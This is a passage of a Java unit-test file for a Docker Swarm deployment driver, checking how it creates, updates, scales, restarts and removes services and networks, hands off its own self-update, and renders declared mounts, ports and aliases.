    assertNull(SwarmDeploymentDriver.parseStartedAt("<no value>"));
    assertNull(SwarmDeploymentDriver.parseStartedAt(""));
    assertNull(SwarmDeploymentDriver.parseStartedAt(null));
  }

  @Test
  void theInFlightUpdateDoesNotOutliveItsVerdict() {
    // The issue instant is state carried between two calls on one bean, so it has to be consumed
    // by the answer: a deployment that kept it would make the NEXT question about this service
    // wait for an update nobody issued.
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(".UpdateStatus", result(0, "completed|" + stamp(ISSUED) + "|update completed"));

    assertEquals(
        DeploymentDriver.ConvergenceOutcome.CONVERGED,
        driver.awaitConverged("dev-qits-gateway", Duration.ZERO).outcome());

    cli.script(
        ".UpdateStatus", result(0, "completed|" + stamp(ISSUED.minusSeconds(3600)) + "|done"));
    assertEquals(
        DeploymentDriver.ConvergenceOutcome.CONVERGED,
        driver.awaitConverged("dev-qits-gateway", Duration.ZERO).outcome(),
        "nothing is in flight now, so the field is read the way the sweep reads it");
  }

  @Test
  void aFreshlyCreatedServiceHasNoUpdateStatusAndIsJudgedByItsTask() {
    // The first deployment of an application is a `service create`, and swarm records an update
    // status only from the first update onward. A task is Running only once its healthcheck passed,
    // which is the same statement the missing field would have made — and, unlike an update, there
    // is no predecessor whose task could answer instead.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}}", result(1, "no such service"));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(spec()).outcome());
    cli.script(".UpdateStatus", result(0, "||"));
    cli.script(
        "service ps",
        result(0, "Starting less than a second ago"),
        result(0, "Running 2 seconds ago"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.CONVERGED, converged.outcome());
  }

  @Test
  void aFirstDeploymentWhoseTaskDiesIsAFailedDeployment() {
    SwarmDeploymentDriver driver = driver();
    cli.script(".UpdateStatus", result(0, "||"));
    cli.script("service ps", result(0, "Failed 1 second ago"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(2));

    assertEquals(DeploymentDriver.ConvergenceOutcome.FAILED, converged.outcome());
    assertTrue(converged.detail().contains("no task"), converged.detail());
  }

  @Test
  void aServiceSwarmDoesNotHaveEndsTheWaitAtOnce() {
    SwarmDeploymentDriver driver = driver();
    cli.script(".UpdateStatus", result(1, "Error: no such service: dev-qits-gateway"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.FAILED, converged.outcome());
    assertTrue(converged.detail().contains("no service"), converged.detail());
  }

  @Test
  void observationSpeaksTheGatesVocabulary() {
    // The observer settles rows on HealthGate.healthy, so a swarm task state has to arrive in the
    // same spelling a docker inspect does. Starting is PENDING, exactly as restarting is.
    SwarmDeploymentDriver driver = driver();
    cli.script("service ps", result(0, "Running 4 minutes ago"));
    assertTrue(HealthGate.healthy(driver.observe("dev-qits-gateway")));

    driver = driver();
    cli.script("service ps", result(0, "Starting less than a second ago"));
    assertEquals("starting/unhealthy", driver.observe("dev-qits-gateway").state());

    driver = driver();
    cli.script("service ps", result(0, "Shutdown 3 minutes ago"));
    assertEquals("exited/unhealthy", driver.observe("dev-qits-gateway").state());

    driver = driver();
    cli.script("service ps", result(1, "Error: no such service: dev-qits-gateway"));
    assertEquals(
        "Error: no such service: dev-qits-gateway",
        driver.observe("dev-qits-gateway").gone(),
        "a service swarm does not have is gone, which is a structural fact");
  }

  @Test
  void observationFallsBackToTheStackNamedService() {
    // The deployer's self-update keeps its seed-stack service, and the observer must read it
    // there: asking only the bare alias flipped a healthy self-updated deployer to FAILED on two
    // "no such service" passes.
    SwarmDeploymentDriver driver = driver();
    cli.script("service ps dev-qits-gateway", result(1, "Error: no such service: dev-qits-gateway"));
    cli.script("service ps qits_dev-qits-gateway", result(0, "Running 4 minutes ago"));

    assertTrue(HealthGate.healthy(driver.observe("dev-qits-gateway")));
  }

  @Test
  void anOverlayIsAttachableSoPlainContainersKeepWorkingOnIt() {
    List<String> argv =
        driver()
            .buildNetworkCreateArgv(
                new DeploymentDriver.Network(
                    "qits-net", null, DeploymentDriver.NetworkKind.BUNDLE, null));

    assertEquals(
        List.of("docker", "network", "create", "-d", "overlay", "--attachable"),
        argv.subList(0, 6));
    assertTrue(argv.contains("qits.platform.deployments.network=bundle"));
    assertEquals("qits-net", argv.get(argv.size() - 1));
  }

  @Test
  void onlyTheCollapsedNetworksAreEverMade() {
    // The caller asks for a per-application network on every deployment, because it is the same
    // state machine. Making one would be an overlay no service is ever on.
    SwarmDeploymentDriver driver = driver();

    assertFalse(
        driver.ensureNetwork(
            new DeploymentDriver.Network(
                "qits-env-dev-qits-gateway",
                "env-id",
                DeploymentDriver.NetworkKind.APPLICATION,
                "qits-gateway")));
    assertTrue(cli.calls.isEmpty(), "not even a lookup: " + cli.calls);
  }

  @Test
  void aNetworkIsRemovableASecondAfterItsServicesGoSoTheRemovalRetries() {
    // Measured: the tasks' endpoints outlive the `service rm` that ordered them away, so a single
    // attempt reports a failure that is only early.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        "network rm",
        result(1, "Error response from daemon: network qits-env-dev has active endpoints"),
        result(1, "Error response from daemon: network qits-env-dev has active endpoints"),
        result(0, "qits-env-dev"));

    driver.removeNetwork("qits-env-dev");

    assertEquals(3, cli.count("network rm"), "it kept trying: " + cli.calls);
  }

  @Test
  void aNetworkNobodyHasIsNotRetriedAtAll() {
    SwarmDeploymentDriver driver = driver();
    cli.script("network rm", result(1, "Error: No such network: qits-env-gone"));

    driver.removeNetwork("qits-env-gone");

    assertEquals(1, cli.count("network rm"));
  }

  @Test
  void anEnvironmentTeardownRemovesItsServicesByLabel() {
    SwarmDeploymentDriver driver = driver();
    cli.script("service ls", result(0, "svc-a\nsvc-b\n"));

    assertEquals(2, driver.removeEnvironmentContainers("env-id"));

    List<String> listed = cli.matching("service ls");
    assertTrue(
        listed.contains("label=qits.platform.deployments.environment=env-id"), listed.toString());
    assertEquals(
        List.of("docker", "service", "rm", "svc-a", "svc-b"), cli.matching("service rm"));
  }

  @Test
  void retiringATierServiceIsOneServiceRmAndTouchesNoVolume() {
    // The plane conversion's runtime half: the application serves from the bare alias now, and the
    // <env>-<app> service the old rows named is removed. One argv, and the whole of it — there is
    // no volume flag on `service rm` to leave off, because the service object is all swarm removes.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));

    driver.removeService("dev-qits-gateway");

    assertEquals(
        List.of("docker", "service", "rm", "dev-qits-gateway"), cli.matching("service rm"));
  }

  @Test
  void retiringAnAbsentServiceIsALogLineNotAFailure() {
    // Idempotent by the same inspect every other read here uses. It has to be: a conversion may be
    // re-driven, and a row written by the docker-era code names a container rather than a service —
    // which no orchestrator holds and which must not turn a healthy deployment into a diagnosis.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gone", result(1, "no such service"));

    driver.removeService("dev-qits-gone");

    assertEquals(0, cli.count("service rm"), "nothing was removed: " + cli.calls);
  }

  @Test
  void aServiceRmTheDaemonRefusesIsAWarningNotAThrow() {
    // The deployment this runs behind is live, converged and about to be announced. An orphaned old
    // service is an operator's one-line cleanup; an exception would be a healthy deployment
    // recorded as broken.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-stuck", result(0, "svc123"));
    cli.script("service rm", result(1, "rpc error: code = Unavailable"));

    driver.removeService("dev-qits-stuck");

    assertEquals(1, cli.count("service rm"), "it was attempted exactly once: " + cli.calls);
  }

  @Test
  void aSelfUpdateIsHandedToTheManagerRatherThanAwaited() {
    // Swarm arbitrates a succession no process can arbitrate for itself: the manager lives in the
    // daemon, so it can stop this task, start the successor and revert the spec if the successor
    // never goes healthy. Nothing here waits for that — this process is what is being replaced.
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("this-task-container");
    cli.script("--format {{.ID}}", result(0, "svc123"));
    // Swarm labels every task container with the service it belongs to; this task's says the
    // service being deployed is the one this process runs as.
    cli.script("Config.Labels", result(0, "dev-qits-gateway"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    assertFalse(cli.matching("service update").isEmpty(), "the update was still issued");
  }

  @Test
  void aSelfStillRunningAsTheSeedStackServiceUpdatesThatServiceInPlace() {
    // The bootstrap starts the deployer as the seed stack's service, so its own label is the
    // stack-prefixed name. The self-update must target THAT service — a bare-named sibling would
    // be a second deployer on the same registry — and the seed twin is never reaped: it is self.
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("this-task-container");
    cli.script("--format {{.ID}}", result(0, "svc123"));
    cli.script("Config.Labels", result(0, "qits_dev-qits-gateway"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    List<String> update = cli.matching("service update");
    assertEquals(
        "qits_dev-qits-gateway", update.get(update.size() - 1), "the stack-named service is the target");
    assertTrue(cli.matching("service rm").isEmpty(), "its own seed service is not reaped");
  }

  @Test
  void aRenamedServiceIsACreateBesideTheOneThisProcessRunsAs() {
    // This test was `aFlipToThePlatformPlaneIsACreateBesideTheEnvNamedService`, and it drove the
    // case with a PLATFORM spec: the deployer re-planing itself asked for the bare alias while the
    // process ran as the env-named service. The plane is deleted, so there is no re-planing left to
    // stage — but the SITUATION it exercised is exactly the one the plane's deletion creates, with
    // the two names the other way round.
    //
    // A swarm service's NAME is its address and swarm cannot rename one, so the nine services that
    // were the plane are renamed by being created anew: `qits-ci` becomes `dev-qits-ci`, a second
    // service, while the first is still serving. (That is why the qualified name was granted as an
    // extra network alias one release earlier — nothing is left dialling a name nothing answers to
    // while the two coexist.) Here this process runs as the old bare-named service and the spec
    // asks for the qualified one: two different services, so this is NOT a self-update, nothing is
    // handed off, the successor is created beside the predecessor, and `reap` removes nothing —
    // a replace is normally in place, and this is not a replace. Removing the predecessor is a hand
    // step; README's "Self-update takes an orchestrator" spells it out.
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("this-task-container");
    cli.script("Config.Labels", result(0, "qits-gateway"));
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));

    DeploymentDriver.ApplyResult applied =
        driver.apply(spec(DeploymentDriver.UpdateOrder.STOP_FIRST, List.of()));

    assertEquals(
        DeploymentDriver.ApplyOutcome.APPLIED,
        applied.outcome(),
        "the bare-named predecessor is not this spec's service, so nothing is handed off");
    List<String> create = cli.matching("service create");
    assertTrue(create.containsAll(List.of("--name", "dev-qits-gateway")), create.toString());
    assertTrue(
        cli.matching("service rm").isEmpty(), "nothing removes the bare-named predecessor for us");
  }

  @Test
  void theSeedTwinIsRemovedBeforeTheSuccessorTakesItsAliasAndPorts() {
    // First pipeline deploy of an application the seed stack still serves: the twin holds the
    // wire alias (DNS would round-robin between the two) and any host-mode ports (the successor
    // would sit Pending on them forever), so it goes first.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(0, "twin123"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertEquals(
        List.of("docker", "service", "rm", "qits_dev-qits-gateway"), cli.matching("service rm"));
    assertFalse(cli.matching("service create").isEmpty(), "the successor is still created");
    int rmAt = cli.calls.indexOf(List.of("docker", "service", "rm", "qits_dev-qits-gateway"));
    int createAt =
        cli.calls.indexOf(cli.matching("service create"));
    assertTrue(rmAt < createAt, "the twin goes before the successor is created");
  }

  @Test
  void theRunningImageIsReadWithSwarmsUpdateStatusBesideIt() {
    // The startup sweep's evidence, in one inspect: what the service runs, and swarm's account of
    // the update that put it there. The image is the verdict — UpdateStatus holds the most recent
    // update alone, so a later deployment overwrites what it said about this row.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        "Spec.TaskTemplate.ContainerSpec.Image",
        result(0, IMAGE + "|rollback_completed|" + stamp(ISSUED) + "|rollback completed\n"));

    DeploymentDriver.RunningImage running = driver.runningImage("dev-qits-gateway").orElseThrow();

    assertEquals(IMAGE, running.imageRef());
    assertEquals("rollback_completed: rollback completed", running.detail());
    List<String> argv = cli.matching("service inspect");
    assertEquals(
        List.of(
            "docker",
            "service",
            "inspect",
            "--format",
            SwarmDeploymentDriver.RUNNING_IMAGE_FORMAT,
            "dev-qits-gateway"),
        argv);
  }

  @Test
  void theRunningImageFallsBackToTheStackNamedService() {
    // The deployer's own self-update targets the stack-named service it runs as, so the
    // successor's startup sweep reads its evidence there too — asking only the bare alias
    // settled a succeeded self-update as "interrupted".
    SwarmDeploymentDriver driver = driver();
    cli.script("{{end}} dev-qits-gateway", result(1, "Error: no such service: dev-qits-gateway"));
    cli.script(
        "{{end}} qits_dev-qits-gateway",
        result(0, IMAGE + "|completed|" + stamp(ISSUED) + "|update completed\n"));

    DeploymentDriver.RunningImage running = driver.runningImage("dev-qits-gateway").orElseThrow();

    assertEquals(IMAGE, running.imageRef());
    assertEquals("completed: update completed", running.detail());
  }

  @Test
  void aServiceSwarmDoesNotHaveIsNoEvidenceAtAll() {
    // "No such service" is not a rollback and not a success; the sweep fails the row as interrupted
    // rather than reading a verdict out of an error message.
    SwarmDeploymentDriver driver = driver();
    cli.script("service inspect", result(1, "Error: no such service: dev-qits-gone"));

    assertTrue(driver.runningImage("dev-qits-gone").isEmpty());
  }

  @Test
  void aServiceNothingHasUpdatedYetCarriesItsImageAndNoWords() {
    SwarmDeploymentDriver driver = driver();
    cli.script("Spec.TaskTemplate.ContainerSpec.Image", result(0, IMAGE + "|||\n"));

    DeploymentDriver.RunningImage running = driver.runningImage("dev-qits-gateway").orElseThrow();

    assertEquals(IMAGE, running.imageRef());
    assertNull(running.detail(), "a service created and never updated has no UpdateStatus");
  }

  @Test
  void aRefusedUpdateIsARefusedDeploymentWithSwarmsWords() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}}", result(0, "svc123"));
    cli.script("service update", result(1, "Error response from daemon: rpc error"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertTrue(applied.detail().contains("rpc error"), applied.detail());
  }

  // --- the operator's two levers ----------------------------------------------------------------

  @Test
  void aScaleIsAServiceUpdateThatStatesTheCountAndNothingElse() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));

    DeploymentDriver.ScaleResult scaled = driver.scale("dev-qits-gateway", 0);

    assertEquals(DeploymentDriver.ScaleOutcome.SCALED, scaled.outcome());
    List<String> argv = cli.matching("service update");
    assertEquals(
        List.of(
            "docker", "service", "update", "--detach", "--replicas", "0", "dev-qits-gateway"),
        argv,
        "a scale changes the count and touches nothing else about the service");
  }

  @Test
  void scalingSomethingTheOrchestratorDoesNotHaveIsRefusedRatherThanAttempted() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}}", result(1, "Error: no such service: dev-qits-gateway"));

    DeploymentDriver.ScaleResult scaled = driver.scale("dev-qits-gateway", 1);

    assertEquals(DeploymentDriver.ScaleOutcome.REFUSED, scaled.outcome());
    assertTrue(scaled.detail().contains("no service dev-qits-gateway"), scaled.detail());
    assertEquals(0, cli.count("service update"), "nothing was issued");
  }

  @Test
  void theSeedStacksTwinIsWhatAnOperatorsScaleFindsWhenTheBareNameIsNotThere() {
    // The same fallback observe() and runningImage() have: on a platform whose deployer still runs
    // as the seed, the service really is called qits_dev-qits-gateway and an operator's lever must
    // reach it rather than report that the application does not exist.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(0, "svc123"));

    assertEquals(DeploymentDriver.ScaleOutcome.SCALED, driver.scale("dev-qits-gateway", 0).outcome());
    assertTrue(cli.matching("service update").contains("qits_dev-qits-gateway"));
  }

  @Test
  void theDeployersOwnServiceCannotBeScaledToZeroAndNothingIsIssued() {
    // There would be nothing left to scale it back up, and the API that would have done it is what
    // stops answering.
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("task-container-id");
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("com.docker.swarm.service.name", result(0, "dev-qits-gateway"));

    DeploymentDriver.ScaleResult scaled = driver.scale("dev-qits-gateway", 0);

    assertEquals(DeploymentDriver.ScaleOutcome.REFUSED, scaled.outcome());
    assertTrue(scaled.detail().contains("nothing would be left to scale it back up"), scaled.detail());
    assertEquals(0, cli.count("service update"), "the refusal happens before anything is issued");
  }

  @Test
  void scalingTheDeployerUpIsAllowedAndIsHandedToTheManager() {
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("task-container-id");
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("com.docker.swarm.service.name", result(0, "dev-qits-gateway"));

    DeploymentDriver.ScaleResult scaled = driver.scale("dev-qits-gateway", 1);

    assertEquals(DeploymentDriver.ScaleOutcome.HANDED_OFF, scaled.outcome());
    assertTrue(scaled.applied());
  }

  @Test
  void aRestartIsAForcedUpdateThatSaysNothingAboutWhatTheServiceRuns() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script(".Spec.Mode.Replicated", result(0, "1"));

    DeploymentDriver.ScaleResult restarted = driver.restart("dev-qits-gateway");

    assertEquals(DeploymentDriver.ScaleOutcome.SCALED, restarted.outcome());
    assertEquals(
        List.of("docker", "service", "update", "--detach", "--force", "dev-qits-gateway"),
        cli.matching("--force"),
        "no image, no environment, no labels: a bounce is not a deployment");
  }

  @Test
  void restartingAServiceDeclaredToRunNoTasksIsRefusedRatherThanReportedAsABounce() {
    // `--force` on a service at 0 replicas succeeds and does nothing at all, so an operator would
    // be told a stopped application had been restarted.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script(".Spec.Mode.Replicated", result(0, "0"));

    DeploymentDriver.ScaleResult restarted = driver.restart("dev-qits-gateway");

    assertEquals(DeploymentDriver.ScaleOutcome.REFUSED, restarted.outcome());
    assertTrue(restarted.detail().contains("scale it up"), restarted.detail());
    assertEquals(0, cli.count("--force"));
  }

  @Test
  void theDesiredCountIsReadOffTheServiceSpec() {
    SwarmDeploymentDriver driver = driver();
    cli.script(".Spec.Mode.Replicated", result(0, "0\n"));

    assertEquals(0, driver.desiredReplicas("dev-qits-gateway").getAsInt());
  }

  @Test
  void aRuntimeThatCannotAnswerDeclaresNothingRatherThanZero() {
    // The whole safety of the observer's third arm: an unreadable answer read as a deliberate zero
    // would turn every outage into a pause nobody is ever paged for.
    SwarmDeploymentDriver driver = driver();
    cli.script(".Spec.Mode.Replicated", result(1, "no such service"));

    assertTrue(driver.desiredReplicas("dev-qits-gateway").isEmpty());
    assertTrue(SwarmDeploymentDriver.parseReplicas("<no value>").isEmpty());
    assertTrue(SwarmDeploymentDriver.parseReplicas("").isEmpty());
    assertTrue(SwarmDeploymentDriver.parseReplicas(null).isEmpty());
    assertEquals(3, SwarmDeploymentDriver.parseReplicas(" 3 ").getAsInt());
  }

  @Test
  void aDeploymentRestatesTheReplicaCountSoAPausedApplicationComesBackWithIt() {
    // A service left at 0 takes `service update --image` happily: swarm has no task to converge, so
    // the update completes at once and the row is recorded ACTIVE with nothing running behind it.
    List<String> argv = driver().buildUpdateArgv(spec(), "dev-qits-gateway");

    int flag = argv.indexOf("--replicas");
    assertTrue(flag >= 0, argv.toString());
    assertEquals("1", argv.get(flag + 1));
  }

  // --- replicas: from deployments.yml (qits-2523) --------------------------------------------

  private DeploymentDriver.ServiceSpec withReplicas(int replicas) {
    return withShape(
        spec(), new DeclaredShape(List.of(), List.of(), List.of(), List.of(), List.of(), replicas));
  }

  @Test
  void declaredReplicasReachTheCreateRolledOneTaskAtATimeStartFirst() {
    List<String> argv =
        driver().buildCreateArgv(withReplicas(2), "dev-qits-gateway", List.of("qits-net"));

    int flag = argv.indexOf("--replicas");
    assertEquals("2", argv.get(flag + 1), argv.toString());
    int parallelism = argv.indexOf("--update-parallelism");
    assertTrue(parallelism > 0, argv.toString());
    assertEquals("1", argv.get(parallelism + 1));
    assertTrue(argv.containsAll(List.of("--update-order", "start-first")), argv.toString());
    assertEquals(1, flagCount(argv, "--update-parallelism"), argv.toString());
  }

  @Test
  void aDeploymentRestatesTheDeclaredReplicaCountWhateverItWasScaledTo() {
    // The scale door's count lasts until the next deployment, which puts the declared one back.
    List<String> argv = driver().buildUpdateArgv(withReplicas(3), "dev-qits-gateway");

    int flag = argv.indexOf("--replicas");
    assertEquals("3", argv.get(flag + 1), argv.toString());
    int parallelism = argv.indexOf("--update-parallelism");
    assertTrue(parallelism > 0, argv.toString());
    assertEquals("1", argv.get(parallelism + 1));
    assertTrue(argv.containsAll(List.of("--update-order", "start-first")), argv.toString());
    assertEquals("dev-qits-gateway", argv.get(argv.size() - 1), "the service stays the last word");
  }

  @Test
  void aOneTaskServiceCarriesNoParallelismFlagSoItsArgvIsUnchanged() {
    assertFalse(
        driver()
            .buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"))
            .contains("--update-parallelism"));
    assertFalse(
        driver().buildUpdateArgv(spec(), "dev-qits-gateway").contains("--update-parallelism"));
  }

  @Test
  void aFirstDeploymentOfTwoTasksConvergesOnlyOnceBothRun() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}}", result(1, "no such service"));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(withReplicas(2)).outcome());
    assertTrue(
        String.join(" ", cli.matching("service create")).contains("--replicas 2"),
        cli.calls.toString());
    cli.script(".UpdateStatus", result(0, "||"));
    cli.script(
        "service ps",
        result(0, "Running 2 seconds ago\nStarting less than a second ago"),
        result(0, "Running 3 seconds ago\nRunning 1 second ago"));
    int before = cli.count("service ps");

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.CONVERGED, converged.outcome());
    // One running task of two is half a deployment: the first reading is not the verdict.
    assertEquals(2, cli.count("service ps") - before, cli.calls.toString());
  }

  // --- the scripted seam --------------------------------------------------------------------

  /** A container id file of this test's own, so nothing here depends on the build host. */
  private static Path hostnameFile(String id) {
    try {
      Path file = Files.createTempFile("qits-swarm-hostname", "");
      file.toFile().deleteOnExit();
      Files.writeString(file, id + "\n");
      return file;
    } catch (IOException e) {
      throw new IllegalStateException(e);
    }
  }

  private static ContainerProcess.Result result(int exitCode, String output) {
    return new ContainerProcess.Result(exitCode, output, false, false);
  }

  /**
   * The docker CLI, scripted by a substring of the argv. Answers are consumed in order and the last
   * one repeats, which is what makes a polling test a list of readings rather than a state machine.
   */
  // --- the declared shape: binds, publishes, aliases from deployments.yml (qits-765) ----------

  /** The same spec, from a repository whose {@code deployments.yml} declares this shape. */
  private static DeploymentDriver.ServiceSpec withShape(
      DeploymentDriver.ServiceSpec spec, DeclaredShape shape) {
    return new DeploymentDriver.ServiceSpec(
        spec.environmentId(),
        spec.environmentName(),
        spec.applicationId(),
        spec.applicationName(),
        spec.deploymentId(),
        spec.commitSha(),
        spec.version(),
        spec.deploymentName(),
        spec.wireAlias(),
        spec.networks(),
        spec.imageRef(),
        spec.healthPath(),
        spec.healthCmd(),
        spec.availableOnEnv(),
        spec.updateOrder(),
        spec.publishMode(),
        spec.resources(),
        spec.volumes(),
        spec.stopGracePeriod(),
        shape);
  }

  /** What the edge declares: the socket, both ports and the four vhost aliases. */
  private static DeclaredShape edgeShape() {
    return new DeclaredShape(
        List.of(
            new ServiceExtras.Mount(
                ServiceExtras.MountKind.BIND,
                "/var/run/docker.sock",
                "/var/run/docker.sock",
                false)),
        List.of("${QITS_PORT}:8080", "443:8443"),
        List.of(
            "registry.${QITS_ENVIRONMENT}.localhost",
            "mirror.${QITS_ENVIRONMENT}.localhost",
            "githost.${QITS_ENVIRONMENT}.localhost",
            "githost.${QITS_ENVIRONMENT}.internal"));
  }

  /** A file standing in for the docker socket, and the gid the driver will read off it. */
  private static String fakeSocketGid(SwarmDeploymentDriver driver) throws IOException {
    Path socket = Files.createTempFile("docker", ".sock");
    socket.toFile().deleteOnExit();
    driver.scriptDockerSocket(socket);
    return String.valueOf(Files.getAttribute(socket, "unix:gid"));
  }

  private static long occurrences(List<String> argv, String flag, String value) {
    long count = 0;
    for (int index = 0; index < argv.size() - 1; index++) {
      if (flag.equals(argv.get(index)) && value.equals(argv.get(index + 1))) {
        count++;
      }
    }
    return count;
  }

  private static long flagCount(List<String> argv, String flag) {
    return argv.stream().filter(flag::equals).count();
  }

  @Test
  void aDeclaredShapeAloneIsRenderedByTheCreateWithTheEnvironmentPutIn() throws IOException {
    SwarmDeploymentDriver driver = driver();
    String gid = fakeSocketGid(driver);

    List<String> argv =
        driver.buildCreateArgv(withShape(spec(), edgeShape()), "dev-qits-gateway", List.of("qits-net"));

    assertTrue(
        argv.containsAll(
            List.of("--mount", "type=bind,source=/var/run/docker.sock,target=/var/run/docker.sock")),
        argv.toString());
    assertTrue(
        argv.containsAll(List.of("--publish", "published=8080,target=8080,mode=host")),
        argv.toString());
    assertTrue(
        argv.containsAll(List.of("--publish", "published=443,target=8443,mode=host")),
        argv.toString());
    assertTrue(
        argv.contains(
            "name=qits-net,alias=registry.dev.localhost,alias=mirror.dev.localhost"
                + ",alias=githost.dev.localhost,alias=githost.dev.internal"),
        argv.toString());
    // Binding the socket earns the socket's own group, read off the socket this process mounts.
    assertTrue(argv.containsAll(List.of("--group", gid)), argv.toString());
    assertEquals(1, flagCount(argv, "--group"), argv.toString());
  }

  @Test
  void anApplicationThatDeclaresNoShapeGetsTheArgvItAlwaysGot() {
    // Every file that exists today: the extras alone, byte for byte, and no socket is asked about.
    Map<String, String> extras =
        Map.of(
            DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[0]",
                "bind:/var/run/docker.sock:/var/run/docker.sock",
            DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]", "8080:8080",
            DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.groups[0]", "989",
            DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]", "registry.dev.localhost");
    SwarmDeploymentDriver plain = driver(extras);
    List<String> before = plain.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    SwarmDeploymentDriver shaped = driver(extras);
    shaped.scriptDockerSocket(Path.of("/nonexistent/docker.sock"));
    List<String> after =
        shaped.buildCreateArgv(
            withShape(spec(), DeclaredShape.NONE), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(before, after);
    assertTrue(after.containsAll(List.of("--group", "989")), after.toString());
  }

  @Test
  void theDeclarationAndTheExtrasSayingTheSameThingRenderEachOnce() throws IOException {
    // THE MIGRATION STEP, as volumes had it: until qits-1393 retires the extras source, the edge's
    // shape is stated twice — in its own file and in deployment config. Swarm refuses two mounts on
    // one target and two publishes of one port, so the union is deduplicated, and the declaration
    // wins where the two disagree about what fills a target.
    SwarmDeploymentDriver driver =
        driver(
            Map.ofEntries(
                Map.entry(
                    DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[0]",
                    "bind:/var/run/docker.sock:/var/run/docker.sock"),
                Map.entry(
                    DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[1]",
                    "volume:qits-gateway-certs:/certs"),
                Map.entry(
                    DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[2]",
                    "volume:qits-gateway-letsencrypt:/work/.letsencrypt"),
                Map.entry(DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[0]", "8080:8080"),
                Map.entry(
                    DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[1]", "443:9443/tcp"),
                Map.entry(
                    DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.publishes[2]", "5353:53/udp"),
                Map.entry(
                    DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[0]",
                    "registry.dev.localhost"),
                Map.entry(
                    DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.aliases[1]",
                    "dev-qits-platform-edge"),
                Map.entry(DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.groups[0]", "989")));
    String gid = fakeSocketGid(driver);
    DeclaredShape shape =
        new DeclaredShape(
            List.of(
                new ServiceExtras.Mount(
                    ServiceExtras.MountKind.BIND,
                    "/var/run/docker.sock",
                    "/var/run/docker.sock",
                    false),
                new ServiceExtras.Mount(ServiceExtras.MountKind.BIND, "/srv/certs", "/certs", true)),
            List.of("${QITS_PORT}:8080", "443:8443"),
            List.of("registry.${QITS_ENVIRONMENT}.localhost"));

    List<String> argv =
        driver.buildCreateArgv(withShape(spec(), shape), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(
        1,
        argv.stream().filter(argument -> argument.contains("target=/var/run/docker.sock")).count(),
        argv.toString());
    // Same target, another source: the declaration wins and the config mount is dropped.
    assertTrue(
        argv.containsAll(List.of("--mount", "type=bind,source=/srv/certs,target=/certs,readonly")),
        argv.toString());
